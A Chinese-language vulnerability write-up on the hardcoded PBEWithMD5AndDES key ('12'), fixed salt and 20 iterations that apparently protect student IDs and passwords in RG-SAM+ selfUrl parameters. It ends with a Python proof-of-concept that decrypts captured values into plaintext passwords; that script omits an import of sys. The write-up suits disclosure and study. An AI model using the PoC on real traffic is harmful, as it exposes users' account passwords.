# PBEWithMD5AndDES 加密分析

## 概述

selfUrl 中传递的 name（学号）和 password 使用 Java JCE 标准算法
**PBEWithMD5AndDES** 加密。所有关键参数均硬编码，且全国通用。

---

## 加密参数

| 参数 | 值 | 分析 |
|:----|:----|:----|
| 密钥密码 | `"12"` | 🔴 硬编码，仅2个字符 |
| Salt | `\xc7\x73\x21\x8c\x7e\xc8\xee\x99` | 🔴 固定8字节 |
| 迭代次数 | `20` | 🔴 固定 |
| 加密算法 | DES/CBC/PKCS5Padding | 标准算法 |
| 密钥派生 | PBKDF1 (MD5) | 标准方式 |

---

## 密钥派生流程 (PBKDF1)

```
D0 = HASH("12" + SALT)          # MD5(0x3132c773218c7ec8ee99)
D1 = HASH(D0)                    # MD5(D0)
D2 = HASH(D1)                    # MD5(D1)
...
D19 = HASH(D18)                  # 第20次迭代

取 D19 的前 16 字节:
  [0:8]   = DES 密钥 (56位 + 8位校验)
  [8:16]  = DES 初始化向量 IV
```

---

## 解密验证

```python
from Crypto.Cipher import DES
from Crypto.Util.Padding import unpad
import hashlib

password = "12"
salt = b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'

# 密钥派生
data = password.encode() + salt
for _ in range(20):
    data = hashlib.md5(data).digest()

key = data[:8]
iv = data[8:16]

# DES 解密
cipher = DES.new(key, DES.MODE_CBC, iv)
plain = unpad(cipher.decrypt(ciphertext), 8)
print(plain.decode())  # 明文密码
```

---

## 为什么是致命漏洞

1. **密钥只有 2 个字符** — 即使不知道密钥，穷举也只需要 `95^2 = 9025` 次
2. **Salt 固定** — 失去了抗彩虹表的意义
3. **迭代仅 20 次** — 现代标准推荐 10万次以上
4. **全国通用** — 所有 RG-SAM+ 设备使用相同参数

> 这本质上是"似加密"——看起来是加密算法，实际等于明文传输。
> 唯一真正的安全措施是 selfUrl 通过 HTTPS 传输，但内网访问通常使用 HTTP。

---

## 自解密的 PoC (15 行)

```python
from Crypto.Cipher import DES
from Crypto.Util.Padding import unpad
import hashlib, binascii

pwd, salt = "12", b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'
data = pwd.encode() + salt
for _ in range(20): data = hashlib.md5(data).digest()

ct = binascii.unhexlify(sys.argv[1])
cipher = DES.new(data[:8], DES.MODE_CBC, data[8:16])
print(unpad(cipher.decrypt(ct), 8).decode())
```
